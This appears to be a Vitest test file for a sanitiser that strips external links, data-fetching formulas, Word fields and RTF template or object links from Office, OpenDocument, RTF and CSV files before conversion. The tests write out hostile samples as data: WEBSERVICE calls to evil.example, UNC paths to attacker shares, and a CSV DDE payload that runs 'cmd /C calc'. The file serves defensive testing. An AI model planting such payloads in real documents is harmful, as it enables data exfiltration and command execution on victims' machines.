// @vitest-environment happy-dom
// Backlog round 3, the Office pre-conversion clean-up (T17 to T35): every part is read with a strict XML reader, so no
// spelling hides a link or a formula that fetches, and what cannot be read is not converted. Each hostile file is
// built here; the files in the test corpus go through unchanged.
import { describe, it, expect } from 'vitest';
import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { zipSync, unzipSync, strToU8, strFromU8 } from 'fflate';
import { cleanForOffice, offlinePackage, cleanXml } from '../src/tools/convert/office-clean';

const REL = 'http://schemas.openxmlformats.org/package/2006/relationships';
const IMG = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/image';
const W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"';
const pkg = (parts: Record<string, string | Uint8Array>) => zipSync(Object.fromEntries(Object.entries(parts).map(([k, v]) => [k, typeof v === 'string' ? strToU8(v) : v])));
const part = async (parts: Record<string, string | Uint8Array>, name: string) => strFromU8(unzipSync(await offlinePackage(pkg(parts)))[name]);
const latin = (s: string) => Uint8Array.from(s, c => c.charCodeAt(0));
const unlatin = (b: Uint8Array) => new TextDecoder('latin1').decode(b);
const sheet = (cells: string) => `<?xml version="1.0"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1">${cells}</row></sheetData></worksheet>`;

describe('relationships to outside, whatever the spelling (T17-1, T19-3)', () => {
  it('character references in the target and the mode, and a prefixed element, still lose the address', async () => {
    const rels = `<?xml version="1.0"?><Relationships xmlns="${REL}">
<Relationship Id="r1" Type="${IMG}" Target="&#104;ttp://evil.example/a.png" TargetMode="&#69;xternal"/>
<Relationship Id="r2" Type="${IMG}" Target="&#92;&#92;server\\share\\b.png"/>
<rel:Relationship xmlns:rel="${REL}" Id="r3" Type="${IMG}" Target="http://evil.example/c.png" TargetMode="External"/>
<Relationship Id="r4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://keep.example/" TargetMode="External"/>
<Relationship Id="r5" Type="${IMG}" Target="media/image1.png"/></Relationships>`;
    const out = await part({ 'word/_rels/document.xml.rels': rels }, 'word/_rels/document.xml.rels');
    expect(out).not.toMatch(/evil|server/);
    expect(out.match(/removed-link/g)).toHaveLength(3);
    expect(out).toContain('https://keep.example/');
    expect(out).toContain('media/image1.png');
  });
});

describe('Excel formulas that fetch, however they are written (T18-1, T21-1, T22-1, T27-1, T19-1, T23-1)', () => {
  const fetch = 'WEBSERVICE("http://evil.example/x")';
  it('CDATA, a comment or a processing instruction inside, and spaces in the end tag', async () => {
    for (const f of [`<f><![CDATA[${fetch}]]></f>`, `<f><!--x-->${fetch}</f>`, `<f>WEBSERVICE("http://evi<!--x-->l.example/x")</f>`, `<f><?pi x?>${fetch}</f>`, `<f>${fetch}</f >`, `<f>${fetch}</f\n>`, '<f>&#87;EBSERVICE("http://evil.example/x")</f>']) {
      const out = await part({ 'xl/worksheets/sheet1.xml': sheet(`<c r="A1">${f}<v>old</v></c><c r="B1"><f>SUM(A1)</f><v>1</v></c>`) }, 'xl/worksheets/sheet1.xml');
      expect(out, f).not.toContain('evi');
      expect(out).toContain('<v>old</v>');
      expect(out).toContain('<f>SUM(A1)</f>');
    }
  });
  it('a shared formula written so loses its other cells too', async () => {
    const out = await part({ 'xl/worksheets/sheet1.xml': sheet(`<c r="A1"><f t="shared" ref="A1:A2" si="0">${fetch}</f >1</c><c r="A2"><f t="shared" si="0"/><v>2</v></c>`) }, 'xl/worksheets/sheet1.xml');
    expect(out).not.toContain('<f');
  });
  it('a named entity from a DTD is not read: the file is not converted', async () => {
    await expect(offlinePackage(pkg({ 'xl/worksheets/sheet1.xml': `<!DOCTYPE worksheet [<!ENTITY W "WEBSERVICE">]><worksheet><sheetData><c><f>&W;("http://evil.example/x")</f></c></sheetData></worksheet>` }))).rejects.toThrow('cannot check');
  });
  it('conditional formats, validations, names, table columns and totals, pivot fields', async () => {
    const ws = sheet('<c r="A1"><v>1</v></c>').replace('</worksheet>', `<conditionalFormatting sqref="A1"><cfRule type="expression" priority="1"><formula>${fetch}="a"</formula></cfRule></conditionalFormatting><dataValidations count="1"><dataValidation type="custom" sqref="A1"><formula1>${fetch}</formula1><formula2>LEN(A1)</formula2></dataValidation></dataValidations></worksheet>`);
    const book = `<workbook><definedNames><definedName name="fetch">${fetch}</definedName><definedName name="_xlnm.Print_Area" localSheetId="0">Sheet1!$A$1:$B$2</definedName></definedNames></workbook>`;
    const table = `<table id="1" ref="A1:B2"><tableColumns count="2"><tableColumn id="1" name="A"/><tableColumn id="2" name="B" totalsRowFunction="custom"><calculatedColumnFormula array="1">${fetch}</calculatedColumnFormula><totalsRowFormula>${fetch}</totalsRowFormula></tableColumn></tableColumns></table>`;
    const pivot = `<pivotCacheDefinition><cacheFields count="1"><cacheField name="x" formula="${fetch.replace(/"/g, '&quot;')}" numFmtId="0"/></cacheFields></pivotCacheDefinition>`;
    const z = unzipSync(await offlinePackage(pkg({ 'xl/worksheets/sheet1.xml': ws, 'xl/workbook.xml': book, 'xl/tables/table1.xml': table, 'xl/pivotCache/pivotCacheDefinition1.xml': pivot })));
    for (const p of Object.values(z)) expect(strFromU8(p)).not.toContain('evil');
    expect(strFromU8(z['xl/worksheets/sheet1.xml'])).toContain('<formula>0</formula>');
    expect(strFromU8(z['xl/worksheets/sheet1.xml'])).toContain('<formula2>LEN(A1)</formula2>');
    expect(strFromU8(z['xl/workbook.xml'])).toContain('Sheet1!$A$1:$B$2');
    expect(strFromU8(z['xl/tables/table1.xml'])).toContain('<calculatedColumnFormula array="1">0</calculatedColumnFormula>');
    expect(strFromU8(z['xl/pivotCache/pivotCacheDefinition1.xml'])).toContain('numFmtId="0"');
  });
  it('an equation fraction is not a formula', () => {
    const doc = `<w:document ${W} xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math"><m:oMath><m:f><m:num><m:r><m:t>IMAGE(2)</m:t></m:r></m:num></m:f></m:oMath></w:document>`;
    expect(cleanXml(doc)).toBe(doc);
  });
});

describe('OpenDocument formulas that fetch (T19-2)', () => {
  it('a cell formula, a named expression and a text table formula go; the cell keeps its value', async () => {
    const content = `<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0"><table:named-expressions><table:named-expression table:name="f" table:expression="of:=WEBSERVICE(&quot;http://evil.example/x&quot;)"/></table:named-expressions><table:table-cell table:formula="of:=WEBSERVICE(&quot;http://evil.example/y&quot;)" office:value="3"/><table:table-cell table:formula="of:=SUM([.A1])" office:value="4"/></office:document-content>`;
    const out = await part({ mimetype: 'application/vnd.oasis.opendocument.spreadsheet', 'content.xml': content }, 'content.xml');
    expect(out).not.toContain('evil');
    expect(out).toContain('office:value="3"');
    expect(out).toContain('of:=SUM([.A1])');
  });
});

describe('Word fields, mail merge, pictures by address (T19-4, T24-3, T28-3, T28-4)', () => {
  it('a field that fetches loses its instruction, also split over runs or nested; page numbers stay', async () => {
    const r = (x: string) => `<w:r>${x}</w:r>`, fc = (t: string) => r(`<w:fldChar w:fldCharType="${t}"/>`), it_ = (t: string) => r(`<w:instrText xml:space="preserve">${t}</w:instrText>`);
    const doc = `<w:document ${W}><w:body><w:p>${fc('begin')}${it_(' INCLUDE')}${it_('PICTURE "http://evil.example/a.png" \\d ')}${fc('separate')}${r('<w:t>pic</w:t>')}${fc('end')}</w:p>`
      + `<w:p>${fc('begin')}${it_(' IF 1 = 1 "')}${fc('begin')}${it_(' INCLUDETEXT "\\\\\\\\server\\\\x.docx" ')}${fc('end')}${it_('" ')}${fc('end')}</w:p>`
      + `<w:p>${fc('begin')}${it_(' PAGE ')}${fc('separate')}${r('<w:t>1</w:t>')}${fc('end')}<w:fldSimple w:instr=" LINK Excel.Sheet.12 &quot;\\\\server\\a.xlsx&quot; "><w:r><w:t>linked</w:t></w:r></w:fldSimple><w:fldSimple w:instr=" NUMPAGES "/></w:p></w:body></w:document>`;
    const settings = `<w:settings ${W}><w:updateFields w:val="true"/><w:mailMerge><w:mainDocumentType w:val="formLetters"/><w:dataSource w:val="\\\\attacker\\share\\data.xlsx"/><w:connectString w:val="Provider=x;Data Source=evil.example"/></w:mailMerge><w:zoom w:percent="100"/></w:settings>`;
    const z = unzipSync(await offlinePackage(pkg({ 'word/document.xml': doc, 'word/settings.xml': settings })));
    const d = strFromU8(z['word/document.xml']), s = strFromU8(z['word/settings.xml']);
    expect(d).not.toMatch(/evil|server|INCLUDE|LINK/);
    expect(d).toContain(' PAGE ');
    expect(d).toContain(' NUMPAGES ');
    expect(d).toContain('<w:t>pic</w:t>');
    expect(d).toContain('<w:t>linked</w:t>');
    expect(s).toBe(`<w:settings ${W}><w:zoom w:percent="100"/></w:settings>`);
  });
  it('a VML picture or fill by its address points nowhere, in a document and in a drawing part', async () => {
    const vml = '<v:shape xmlns:v="urn:schemas-microsoft-com:vml"><v:imagedata src="http://evil.example/x.png"/><v:fill src="file:///C:/y.png"/><v:imagedata src="image1.png"/></v:shape>';
    const z = unzipSync(await offlinePackage(pkg({ 'word/document.xml': `<w:document ${W}><w:pict>${vml}</w:pict></w:document>`, 'xl/drawings/vmlDrawing1.vml': `<xml>${vml}</xml>` })));
    for (const p of ['word/document.xml', 'xl/drawings/vmlDrawing1.vml']) {
      const out = strFromU8(z[p]);
      expect(out).not.toMatch(/evil|y\.png/);
      expect(out).toContain('src="image1.png"');
    }
  });
});

describe('parts imported by Word and packages inside packages (T24-1, T25-2, T26-1, T26-2)', () => {
  const doc = `<w:document ${W}><w:body><w:altChunk xmlns:r="x" r:id="rId9"/></w:body></w:document>`;
  it('an HTML part loses its outside pictures; an RTF part loses its fields', async () => {
    const z = unzipSync(await offlinePackage(pkg({ 'word/document.xml': doc, 'word/afchunk.htm': '<html><body><img src="http://evil.example/x.png" alt="pic">text</body></html>', 'word/afchunk.rtf': '{\\rtf1{\\field{\\*\\fldinst {INCLUDEPICTURE "http://evil.example/x.png" \\\\d}}{\\fldrslt picture}}}' })));
    expect(strFromU8(z['word/afchunk.htm'])).not.toContain('evil');
    expect(strFromU8(z['word/afchunk.htm'])).toContain('text');
    expect(strFromU8(z['word/afchunk.rtf'])).not.toContain('evil');
    expect(strFromU8(z['word/afchunk.rtf'])).toContain('picture');
  });
  it('a whole Word document inside is cleaned too', async () => {
    const inner = pkg({ 'word/document.xml': `<w:document ${W}/>`, 'word/_rels/settings.xml.rels': `<Relationships xmlns="${REL}"><Relationship Id="r1" Type="x/attachedTemplate" Target="\\\\attacker\\t.dotm" TargetMode="External"/></Relationships>` });
    const z = unzipSync(await offlinePackage(pkg({ 'word/document.xml': doc, 'word/afchunk.docx': inner })));
    expect(strFromU8(unzipSync(z['word/afchunk.docx'])['word/_rels/settings.xml.rels'])).not.toContain('attacker');
  });
  it('an MHTML part is not converted', async () => {
    const mht = 'MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary="b"\r\n\r\n--b\r\nContent-Type: text/html\r\n\r\n<img src="http://evil.example/x.png">\r\n--b--\r\n';
    await expect(offlinePackage(pkg({ 'word/document.xml': doc, 'word/afchunk.mht': mht }))).rejects.toThrow('cannot check');
  });
});

describe('what the file is, not its name (T23-2, T24-2, T25-1)', () => {
  it('a package with bytes before it is not converted', async () => {
    const z = pkg({ 'word/document.xml': `<w:document ${W}/>` }), shifted = new Uint8Array(16 + z.length);
    shifted.set(z, 16);
    await expect(cleanForOffice('a.docx', shifted)).rejects.toThrow('cannot check');
  });
  it('a web page named .doc or .xls is cleaned as a web page', async () => {
    for (const name of ['report.doc', 'report.xls', 'report.txt']) {
      const out = new TextDecoder().decode(await cleanForOffice(name, strToU8('<html><body><img src="http://evil.example/x.png"><table><tr><td>=WEBSERVICE("http://evil.example/y")</td><td x:fmla="=WEBSERVICE(&quot;http://evil.example/z&quot;)">1</td></tr></table></body></html>')));
      expect(out, name).not.toMatch(/=WEBSERVICE|x\.png|evil\.example\/z/);
    }
  });
  it('a package or RTF named .html is cleaned as what it is, not taken apart as a page', async () => {
    const z = pkg({ 'word/_rels/document.xml.rels': `<Relationships xmlns="${REL}"><Relationship Id="r1" Type="${IMG}" Target="http://evil.example/a.png" TargetMode="External"/></Relationships>` });
    const out = await cleanForOffice('page.html', z);
    expect(strFromU8(unzipSync(out)['word/_rels/document.xml.rels'])).toContain('removed-link');
    const rtf = await cleanForOffice('page.html', latin('{\\rtf1{\\*\\template \\\\host\\t.dot}hello}'));
    expect(unlatin(rtf)).toBe('{\\rtf1hello}');
  });
  it('a Word or Excel XML file (not a package) is not converted', async () => {
    await expect(cleanForOffice('a.xls', strToU8('<?xml version="1.0"?><?mso-application progid="Excel.Sheet"?><Workbook><Cell ss:Formula="=WEBSERVICE(&quot;http://x&quot;)"/></Workbook>'))).rejects.toThrow('cannot check');
  });
});

describe('RTF binary data (T23-3, T29-1, T30-1)', () => {
  const clean = async (s: string) => unlatin(await cleanForOffice('a.rtf', latin(s)));
  it('braces inside \\bin data neither end nor open a group', async () => {
    expect(await clean('{\\rtf1{\\object\\bin3 }}} \\objautlink{\\*\\objclass Excel.Sheet}{\\result shown text}}}')).toBe('{\\rtf1{\\result shown text}}');
    const kept = await clean('{\\rtf1\\ansi{\\object\\objautlink{\\*\\objclass Excel.Sheet}{\\*\\objdata\\bin3{ab}{\\result shown text}}KEEP-ME trailing text}');
    expect(kept).toContain('KEEP-ME trailing text');
    expect(kept).not.toContain('objautlink');
    const field = await clean('{\\rtf1\\ansi{\\field{\\*\\fldinst {INCLUDEPICTURE "http://x/y.png" \\bin2{a\\d}}{\\fldrslt pic}}AFTER-TEXT}');
    expect(field).toContain('pic');
    expect(field).toContain('AFTER-TEXT');
    expect(field).not.toContain('INCLUDEPICTURE');
  });
  it('a group whose opening brace follows \\bin data is still seen', async () => {
    for (const s of ['{\\rtf1\\ansi{\\field\\bin1\\{*\\fldinst {INCLUDEPICTURE "http://evil.example/x.png" \\d}}{\\fldrslt pic}}}', '{\\rtf1\\ansi\\bin1\\{*\\template \\\\\\\\server\\\\share\\\\Normal.dotm}hello}', '{\\rtf1\\ansi\\bin1\\{\\object\\objautlink{\\*\\objclass Excel.Sheet}{\\result shown text}}}']) {
      const out = await clean(s);
      expect(out, s).not.toMatch(/evil|template|objautlink/);
    }
  });
});

describe('text read as a table (T22-2, T35-1)', () => {
  const clean = async (s: string, name = 'a.csv') => unlatin(await cleanForOffice(name, latin(s)));
  it('a cell whose formula fetches keeps its text; other formulas, numbers and the layout stay', async () => {
    const csv = 'a,b,c\r\n=WEBSERVICE("http://evil.example/x"),=SUM(A1:A2),-5\r\n"=WEBSERVICE(""http://evil.example/y"")", +cmd|\' /C calc\'!A0,@IMPORTXML("u","//a")\r\nx;=WEBSERVICE("z");y\tz\t-IMAGE("http://evil.example/p.png")\n';
    const out = await clean(csv);
    expect(out.length).toBe(csv.length);
    expect(out).not.toMatch(/[=+@-](WEBSERVICE|cmd|IMPORTXML|IMAGE)/);
    expect(out).toContain('=SUM(A1:A2)');
    expect(out).toContain(',-5');
    expect(out).toContain('" WEBSERVICE(""http://evil.example/y"")"');
  });
  it('text under a workbook name is read as a table; under a Word name it is left alone', async () => {
    expect(await clean('=WEBSERVICE("u")', 'a.xls')).toBe(' WEBSERVICE("u")');
    expect(await clean('=WEBSERVICE("u")', 'a.txt')).toBe('=WEBSERVICE("u")');
  });
  it('a CSV in UTF-16 is cleaned in UTF-16', async () => {
    const s = '\uFEFFa,=WEBSERVICE("u")', b = new Uint8Array(s.length * 2);
    for (let i = 0; i < s.length; i++) b[2 * i] = s.charCodeAt(i) & 0xff, b[2 * i + 1] = s.charCodeAt(i) >> 8;
    expect(new TextDecoder('utf-16le').decode(await cleanForOffice('a.csv', b))).toBe('a, WEBSERVICE("u")');
  });
});

describe('ordinary files are not changed', () => {
  const dir = join(__dirname, 'fixtures');
  const files = [...readdirSync(join(dir, 'office-corpus')).map(f => join(dir, 'office-corpus', f)), ...['slides-python-pptx.pptx', 'hunt/text-input.xlsx', 'hunt/shared-formula.xlsx', 'hunt/1904-date.xlsx', 'hunt/text-export.xlsx'].map(f => join(dir, f))];
  it.each(files)('%s goes through as it was', async f => {
    const b = new Uint8Array(readFileSync(f));
    expect(await cleanForOffice(f, b)).toBe(b);
  });
});

describe('the converters calculate nothing and stop only their own Office (T34-1, T35-1, T33-3)', () => {
  const rs = readFileSync(join(__dirname, '../src-tauri/src/office.rs'), 'utf8');
  it('Excel is set to manual calculation before the file opens; LibreOffice never recalculates and reads CSV formulas as text', () => {
    expect(rs).toMatch(/\$a\.Calculation=-4135; \$a\.CalculateBeforeSave=\$false; \$w=\$a\.Workbooks\.Open/);
    expect(rs).toContain('oor:name="OOXMLRecalcMode" oor:op="fuse"><value>1<');
    expect(rs).toContain('oor:name="ODFRecalcMode" oor:op="fuse"><value>1<');
    expect(rs).toMatch(/CSV_FILTER: &str = "--infilter=Text - txt - csv \(StarCalc\):44,34,SYSTEM,1,,,false,true,,,false,,false"/);
  });
  it('a conversion that takes too long stops the process it noted, not every Office started since', () => {
    expect(rs).toContain('stop_office(ext, start.elapsed().as_secs() + 5, &pids)');
    expect(rs).toContain('$pre -notcontains $_.Id');
  });
});
